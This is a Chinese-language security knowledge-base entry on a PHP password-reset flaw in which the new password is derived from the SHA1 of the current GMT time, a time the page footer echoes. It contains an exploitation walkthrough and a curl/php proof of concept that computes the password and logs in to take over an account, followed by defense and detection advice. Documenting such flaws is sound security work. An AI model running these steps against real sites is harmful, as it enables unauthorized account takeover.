---
id: web-generic-auth-password-reset-new-password-time-string-sha1-md5
title: 密码重置的新密码由当前 GMT 时间字符串的 SHA1 前 20 位派生（再 MD5 存库）：重置页底部回显同格式时间，按时间算出 20 位口令即可登录
type: scenario
domain: web
path: web/generic/auth
technique: password-reset-new-password-time-string-sha1-truncate-md5
tags:
- web
- php
- auth
- password-reset
- predictable-password
- timestamp
- sha1
- md5
- account-takeover
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1429
  verified_at: '2026-12-20T15:09:17+08:00'
  notes: 已对照原文与图01-18核对：reset.php 用 gmdate 时间串 SHA1 前 20 位再 md5 入库、登录端 md5($_POST['pass'])、页面页脚回显同格式 GMT 时间、demo 用户报 User not found、CSS 注释 Author Email 泄露有效 email+username、重置后按回显时间算得 9997d372a7af4f7a680b（本地复算一致）、UPDATE 硬编码 id=1 均与原文一致；未执行 PoC
url: /docs/web/generic/auth/web-generic-auth-password-reset-new-password-time-string-sha1-md5/
draft: false
kb_aliases:
- 时间字符串哈希重置密码
- gmdate 密码重置
- sha1 时间串取前20位
- 重置页回显时间
- 时间派生新密码
---

## 一句话结论

找回密码接口不生成随机口令，而是把账号密码直接改成「当前 GMT 时间字符串（`gmdate("l jS \of F Y h:i:s A")`，如 `Saturday 15th of September 2018 02:05:51 AM`）的 SHA1 前 20 位，再 `md5()` 后入库」；该时间格式与页面右下角回显的 `Page loaded at ... Standard GMT Time` 完全一致、可直接读出，攻击者只要有一对存在的 email+username（可来自源码/静态文件注释泄露），触发重置后按回显时间本地算出那 20 位串作为口令提交（登录端 `md5($_POST['pass'])` 与库中 md5 比对），即可登录接管。

## 原理

- 登录端：`$pass = md5($_POST['pass']);` 后 `SELECT * FROM ... WHERE email = :email AND pass = :pass` —— 库里存的是 `md5(明文口令)`。
- 重置端（原文 `reset.php`）：按 `email + username` 查到用户后执行
  `$password = substr(hash('sha1', gmdate("l jS \of F Y h:i:s A")), 0, 20); $password = md5($password); UPDATE users SET pass = :pass where id = 1;`
- 新口令是「当前时间」的纯函数：没有随机数、没有盐、不与用户绑定，同一秒内全站一致；格式串为英文长日期+序号+月份+年+时:分:秒+AM/PM。
- 页面（登录/重置页）右下角回显 `Page loaded at Saturday 15th of September 2018 01:41:16 AM Standard GMT Time`，与 `gmdate` 的格式同一套；重置结果页时间是 `Saturday 15th of September 2018 02:05:51 AM`，正是口令派生所用的时间。
- 由于登录端会再 md5 一次，攻击者提交的口令就是那 20 位 SHA1 截断串本身（不是它的 md5）：`echo substr(hash('sha1', 'Saturday 15th of September 2018 02:05:51 AM'), 0, 20);` → `9997d372a7af4f7a680b`。
- 前提是一对存在的 email+username：原文先用 db.sql 里的 demo 用户重置报 "User not found in our database"，后在源码备份的 CSS 注释里找到作者名与邮箱（`Author: ...`、`Author Email: ...`）才重置成功。重置 SQL 硬编码 `where id = 1`，即匹配到任意行都会重置 id=1 用户的口令。
- 秒级边界：若回显时间与重置执行时刻跨秒，按 ±1–2 秒各算一遍试登即可。

## 触发条件

- 密码重置接口凭「email + username」即可重置，重置结果为直接把新口令写入账号；
- 新口令由服务器当前时间（`time()`/`date()`/`gmdate()` 等）确定性派生，且派生式可从源码、备份或报错推断；
- 页脚/响应会回显与派生同一格式的服务器时间（或可对齐到秒）；
- 攻击者掌握一对有效 email+username（源码备份、HTML/CSS/JS 注释、报错、公开页面等）；
- 重置与登录接口无足够速率限制。

## 利用步骤

1. 读源码/备份：`login.php`（`md5($_POST['pass'])` 存库比对）、`reset.php`（新口令派生式、`UPDATE ... where id = 1`）。
2. 从源码、静态文件注释等处收集有效 email+username（本例在 CSS 注释里找到 `Author` 与 `Author Email`）。
3. POST `reset.php` 提交 `email`、`user`，得到 "A new password has been sent to your email"。
4. 读页面底部回显时间（`Page loaded at ... Standard GMT Time`），以同格式时间串计算 `substr(sha1(时间串), 0, 20)`；跨秒则枚举 ±1–2 秒。
5. 以 `email` + 该 20 位串作为口令 POST `login.php` → 登录成功（原图 12/13 后即以该账号进入后台并访问日志文件）。

## PoC

```bash
# 1) 触发重置：email/user 为源码中泄露的合法对
curl -s -X POST "http://target/reset.php" \
  -d "email=<valid@example.com>&user=<username>&submit=1"
# 2) 页面底部回显（同格式、GMT）：
#    Page loaded at Saturday 15th of September 2018 02:05:51 AM Standard GMT Time
# 3) 按同格式时间串计算 20 位口令（跨秒则枚举 ±1~2 秒）
php -r 'echo substr(hash("sha1", "Saturday 15th of September 2018 02:05:51 AM"), 0, 20), "\n";'
# => 9997d372a7af4f7a680b
# 4) 以该 20 位串为口令登录（登录端 md5($_POST[pass]) 命中库中 md5($password)）
curl -s -X POST "http://target/login.php" \
  -d "email=<valid@example.com>&pass=9997d372a7af4f7a680b&submit=1"
```

## 变体与关联

- [[web-generic-auth-password-reset-token-unix-timestamp-md5-bruteforce]]（重置链接 token = md5(unix 时间戳)，按秒级时间窗枚举）
- [[web-generic-auth-otp-derived-from-current-minute-deterministic-reset]]（忘记密码 OTP 由当前分钟数确定性推导）
- [[web-generic-race-condition-time-based-reset-token-collision]]（时间戳派生重置 token 并发碰撞）
- 变体：新口令/令牌/验证码由 `date()`/`gmdate()`/`time()` 派生；页面回显、`Date` 响应头、邮件时间都可用来对齐服务器时间。

## 检测与防御

- 防御：重置口令用 CSPRNG（`random_bytes`）生成，不得用时间派生；重置页不回显服务器时间；重置 SQL 应绑定匹配到的账号行（不能硬编码 `id = 1`）；限制重置频率；HTML/CSS/JS 注释里不要留作者邮箱等账号线索。
- 检测：代码审计 `date(`/`gmdate(`/`time()` 进入密码或令牌生成的路径；监控重置请求频率与同秒多账号同口令的异常。
